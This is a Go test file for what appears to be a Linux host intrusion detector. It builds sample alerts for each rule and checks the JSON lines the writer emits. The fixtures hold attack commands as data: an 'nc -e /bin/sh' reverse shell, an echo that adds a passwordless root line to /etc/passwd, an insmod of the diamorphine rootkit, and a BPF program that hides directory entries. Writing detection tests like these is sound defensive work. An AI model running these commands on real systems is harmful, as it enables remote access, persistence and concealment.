/*
 * @file alerts_test.go
 * @brief Alerts of every rule with realistic values, the same ones that the tests of the alerts with the names of ECS use, and what
 *        the tests of the writer use to read its lines.
 * @author Santiago Caicedo
 */

package ocsf

import (
	"bytes"
	"encoding/json"
	"net/netip"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/santyxswc/shellwatch/internal/app/detect"
	"github.com/santyxswc/shellwatch/internal/app/proctable"
	"github.com/santyxswc/shellwatch/internal/domain"
)

// uptime is how long the machine had been up when the events happened.
const uptime = 3600 * time.Second

// happened is when the events happened.
var happened = time.Date(2026, 1, 2, 3, 4, 5, 6789, time.UTC)

// origin is a machine and a run of which everything is known.
func origin() Origin {
	return Origin{Version: "1.2.3", Run: "RUN42", Hostname: "web-01", BootID: "0b5c1f9e-1111-2222-3333-444455556666"}
}

// key returns the key of a process that started a minute before the events.
func key(pid uint32) domain.ProcKey {
	return domain.ProcKey{PID: pid, StartNs: uint64(uptime - time.Minute)}
}

// socket returns a descriptor that is a TCP socket between two ends.
func socket(local, remote string) domain.Descriptor {
	return domain.Descriptor{
		File: domain.FileID{Dev: 9, Ino: 7000}, Mode: 0o140777,
		Sock: domain.Socket{
			Family: domain.AFInet, Type: 1, Protocol: 6, State: 1,
			Local: netip.MustParseAddrPort(local), Remote: netip.MustParseAddrPort(remote),
		},
	}
}

// subject returns an alert of a rule about a process of a user, with what any
// alert has.
func subject(rule detect.Rule) detect.Alert {
	return detect.Alert{
		BootNs: uint64(uptime), Time: happened,
		Incident: 1, Change: detect.Opened, Severity: detect.SeverityHigh,
		Rules: []detect.Rule{rule}, Rule: rule, Reasons: []string{"first reason", "second reason"},
		Trigger: domain.KindExec,
		Process: domain.Process{Key: key(42), Parent: key(7), UID: 1000, EUID: 1001, Comm: "bash"},
		ExeName: "bash", Filename: "/usr/bin/bash", Args: []string{"bash", "-i"},
		Lineage: []detect.Ancestor{
			{Key: key(42), Comm: "bash"},
			{Key: key(7), Comm: "sshd", ExePath: "/usr/sbin/sshd"},
			{Key: domain.ProcKey{PID: 1}, Comm: "systemd", ExePath: "/usr/lib/systemd/systemd"},
		},
		Complete: true, Cgroup: "/system.slice/ssh.service", Container: "3f2a9c1d3f2a",
		Root: key(42), Signals: 1,
	}
}

// directShell is a shell whose standard descriptors are a connection.
func directShell() detect.Alert {
	a := subject(detect.DirectShell)
	s := socket("10.0.0.5:40000", "10.0.0.9:4444")
	a.Severity, a.Peer = detect.SeverityCritical, s.Sock.Remote
	a.Process.Stdio = [domain.StdioFDs]domain.Descriptor{s, s, {}}
	return a
}

// refusedShell is a program on a connection that asked for a shell and was not
// let run it.
func refusedShell() detect.Alert {
	a := directShell()
	a.Process.Comm, a.ExeName, a.Filename, a.Args = "nc", "nc.openbsd", "/usr/bin/nc.openbsd", []string{"nc", "-e", "/bin/sh", "10.0.0.9", "4444"}
	a.Lineage[0] = detect.Ancestor{Key: key(42), Comm: "nc", ExePath: "/usr/bin/nc.openbsd"}
	a.Trigger, a.Refusals = domain.KindRefused, 1
	a.Reasons = append(a.Reasons, "the execution was refused")
	a.Refused = &domain.Refused{
		Process: a.Process,
		File:    domain.FileID{Dev: 8, Ino: 700}, FileSize: 125_000, FileOwner: 0, FileGroup: 0, FileMode: 0o100755,
		Filename: "/bin/sh", Name: "dash", Asker: "nc.openbsd", ByFile: true,
	}
	return a
}

// relayedShell is a shell between pipes whose other ends a process takes to the
// network.
func relayedShell() detect.Alert {
	a := subject(detect.RelayedShell)
	s := socket("10.0.0.5:40002", "192.0.2.1:9001").Sock
	pipe := domain.Descriptor{File: domain.FileID{Dev: 13, Ino: 100}, Mode: 0o010600}
	a.Process.Stdio = [domain.StdioFDs]domain.Descriptor{pipe, pipe, pipe}
	a.Peer, a.Trigger = s.Remote, domain.KindHoldings
	a.Relays = []detect.Relay{{
		Key: key(50), Comm: "nc", ExePath: "/usr/bin/nc.openbsd", Input: true, Output: true,
		InputVia: key(51), OutputVia: key(52), Socket: s,
	}}
	return a
}

// changed returns the change of credentials that made a user root.
func changed() *domain.Creds {
	before := domain.Cred{UID: 1000, EUID: 1000, SUID: 1000, FSUID: 1000, GID: 1000, EGID: 1000, SGID: 1000, FSGID: 1000}
	all := domain.CapSet(1<<domain.CapSetUID | 1<<domain.CapSysAdmin)
	after := domain.Cred{Effective: all, Permitted: all, UserNS: 4026531837}
	return &domain.Creds{
		Process: domain.Process{Key: key(42), Parent: key(7), UID: 1000, EUID: 1000, Comm: "bash"},
		Old:     before, New: after,
	}
}

// unearnedPrivilege is a process that became root out of nothing.
func unearnedPrivilege() detect.Alert {
	a := subject(detect.UnearnedPrivilege)
	a.Creds, a.Trigger = changed(), domain.KindCreds
	return a
}

// tamperedCredentials is a process whose credentials were written over.
func tamperedCredentials() detect.Alert {
	a := subject(detect.TamperedCredentials)
	a.Creds, a.Trigger = changed(), domain.KindCreds
	a.Creds.Found, a.Creds.InPlace = true, true
	a.Change, a.Severity, a.Signals = detect.Escalated, detect.SeverityCritical, 2
	a.Rules = []detect.Rule{detect.UnearnedPrivilege, detect.TamperedCredentials}
	return a
}

// code returns a file of a user that a process is about to map.
func code() *domain.Code {
	return &domain.Code{
		File: domain.FileID{Dev: 8, Ino: 900}, Owner: 1000, Group: 1001, Mode: 0o100755, Path: "/tmp/evil.so",
	}
}

// foreignCode is a process with privileges that runs code of a user.
func foreignCode() detect.Alert {
	a := subject(detect.ForeignCode)
	a.Code, a.Trigger = code(), domain.KindCode
	return a
}

// untrustedProgram is the execution of a set-user-ID program of a user.
func untrustedProgram() detect.Alert {
	a := subject(detect.UntrustedProgram)
	c := changed()
	c.InExec = true
	c.Program = domain.Program{File: domain.FileID{Dev: 8, Ino: 500}, Owner: 1000, Group: 1000, Mode: 0o104755}
	c.ProgramPath = "/tmp/rootbash"
	a.Creds, a.Trigger = c, domain.KindCreds
	// Inside an execution the path of what runs is not known yet.
	a.Filename, a.ExeName, a.Args = "", "", nil
	return a
}

// unexpectedHelper is a program that the kernel started by itself.
func unexpectedHelper() detect.Alert {
	a := subject(detect.UnexpectedHelper)
	a.Helper, a.Filename, a.ExeName, a.Args = true, "/tmp/x", "x", []string{"/tmp/x"}
	a.Process.UID, a.Process.EUID = 0, 0
	return a
}

// namelessProgram is a program that python executes from a file in memory.
func namelessProgram() detect.Alert {
	a := subject(detect.NamelessProgram)
	a.Severity = detect.SeverityHigh
	a.Filename, a.ExeName, a.Args = "/proc/self/fd/3", "memfd:kworker", []string{"kworker"}
	a.Asker = &proctable.Image{
		Exe: domain.FileID{Dev: 8, Ino: 700}, ExeLayer: domain.FileID{Dev: 9, Ino: 710}, ExeSize: 14520,
		ExeName: "python3.14", ExePath: "/usr/bin/python3",
	}
	return a
}

// foreignModule is an out-of-tree module that insmod loads from the directory
// of temporary files.
func foreignModule() detect.Alert {
	a := subject(detect.ForeignModule)
	a.Severity, a.Trigger = detect.SeverityHigh, domain.KindModule
	a.Filename, a.ExeName, a.Args = "/usr/bin/insmod", "kmod", []string{"insmod", "/tmp/.x/diamorphine.ko"}
	a.Process.UID, a.Process.EUID = 0, 0
	a.Module = &domain.Module{
		Name: "diamorphine", Release: "6.12.0", Taints: domain.TaintOutOfTree | domain.TaintUnsigned,
		SigChecked: true, FromFile: true, File: domain.FileID{Dev: 8, Ino: 950}, Owner: 1000, Group: 1000, Mode: 0o100644,
		DirOwner: 0, DirMode: 0o041777, Path: "/tmp/.x/diamorphine.ko",
	}
	return a
}

// kernelProgram is a tracing program that a loader in a home directory loads.
func kernelProgram() detect.Alert {
	a := subject(detect.KernelProgram)
	a.Severity, a.Trigger = detect.SeverityMedium, domain.KindBPF
	a.Filename, a.ExeName, a.Args = "/usr/local/bin/loader", "loader", []string{"loader"}
	a.Process.UID, a.Process.EUID = 0, 0
	a.BPF = &domain.BPFProgram{ID: 61, Type: domain.BPFTracing, AttachType: 24, Insns: 212, Name: "hide_entries", AttachTo: "filldir64"}
	return a
}

// accountChange is a line that a shell adds to the file of the users, where
// the file is.
func accountChange() detect.Alert {
	a := subject(detect.AccountChange)
	a.Severity, a.Trigger = detect.SeverityMedium, domain.KindAccount
	a.Filename, a.ExeName, a.Args = "/usr/bin/dash", "dash", []string{"sh", "-c", "echo 'lab::0:0::/:/bin/sh' >> /etc/passwd"}
	a.Process.UID, a.Process.EUID = 0, 0
	a.Account = &domain.AccountChange{
		Dir: domain.DirEtc, Name: "passwd", How: domain.AccountOpened, WriteOnly: true,
		File: domain.FileID{Dev: 8, Ino: 960}, Owner: 0, Group: 0, Mode: 0o100644, Links: 1, Size: 2048,
	}
	return a
}

// truncated is a shell of which neither the path nor the arguments fit.
func truncated() detect.Alert {
	a := directShell()
	a.FilenameTruncated, a.ArgsTruncated = true, true
	return a
}

// everyRule returns an alert of each rule.
func everyRule() []detect.Alert {
	return []detect.Alert{
		directShell(), relayedShell(), unearnedPrivilege(), tamperedCredentials(), foreignCode(), untrustedProgram(),
		unexpectedHelper(), namelessProgram(), foreignModule(), kernelProgram(), accountChange(),
	}
}

// lossEv returns the event of some events of several kinds that were lost.
func lossEv() domain.Event {
	return domain.Event{Kind: domain.KindLoss, BootNs: uint64(uptime), Time: happened, Loss: &domain.Loss{
		Lost: map[domain.Kind]uint64{domain.KindExit: 5, domain.KindExec: 1, domain.KindCode: 2, domain.KindFork: 3},
	}}
}

// printableLine fails the test unless the output is one line of printable ASCII
// that is a JSON object.
func printableLine(t *testing.T, out []byte) {
	t.Helper()
	line, ended := bytes.CutSuffix(out, []byte("\n"))
	if !ended {
		t.Fatalf("the line does not end: %q", out)
	}
	for _, c := range line {
		if c < 0x20 || c > 0x7e {
			t.Fatalf("byte %#x in %q", c, line)
		}
	}
	var object map[string]any
	if err := json.Unmarshal(line, &object); err != nil {
		t.Fatalf("not a JSON object: %v: %s", err, line)
	}
}

// decode reads one line, keeping the numbers as they are written.
func decode(t *testing.T, out []byte) map[string]any {
	t.Helper()
	printableLine(t, out)
	var object map[string]any
	dec := json.NewDecoder(bytes.NewReader(out))
	dec.UseNumber()
	if err := dec.Decode(&object); err != nil {
		t.Fatal(err)
	}
	return object
}

// written returns what the writer of an origin writes for an alert.
func written(t *testing.T, from Origin, a detect.Alert) map[string]any {
	t.Helper()
	var buf bytes.Buffer
	if err := NewWriter(&buf, from).Alert(a); err != nil {
		t.Fatalf("Alert: %v", err)
	}
	return decode(t, buf.Bytes())
}

// at returns the value of an attribute by its dotted name, or nil when it is
// not there. A part that is a number is a place in a list.
func at(object map[string]any, name string) any {
	var value any = object
	for part := range strings.SplitSeq(name, ".") {
		switch inside := value.(type) {
		case map[string]any:
			value = inside[part]
		case []any:
			i, err := strconv.Atoi(part)
			if err != nil || i >= len(inside) {
				return nil
			}
			value = inside[i]
		default:
			return nil
		}
	}
	return value
}

// compact writes a value as JSON, to compare it with what is wanted. A field
// that is not there is null.
func compact(t *testing.T, value any) string {
	t.Helper()
	var b strings.Builder
	enc := json.NewEncoder(&b)
	enc.SetEscapeHTML(false)
	if err := enc.Encode(value); err != nil {
		t.Fatal(err)
	}
	return strings.TrimSuffix(b.String(), "\n")
}

// expect compares some attributes of a line with their JSON.
func expect(t *testing.T, object map[string]any, want map[string]string) {
	t.Helper()
	for name, value := range want {
		if got := compact(t, at(object, name)); got != value {
			t.Errorf("%s = %s, want %s", name, got, value)
		}
	}
}
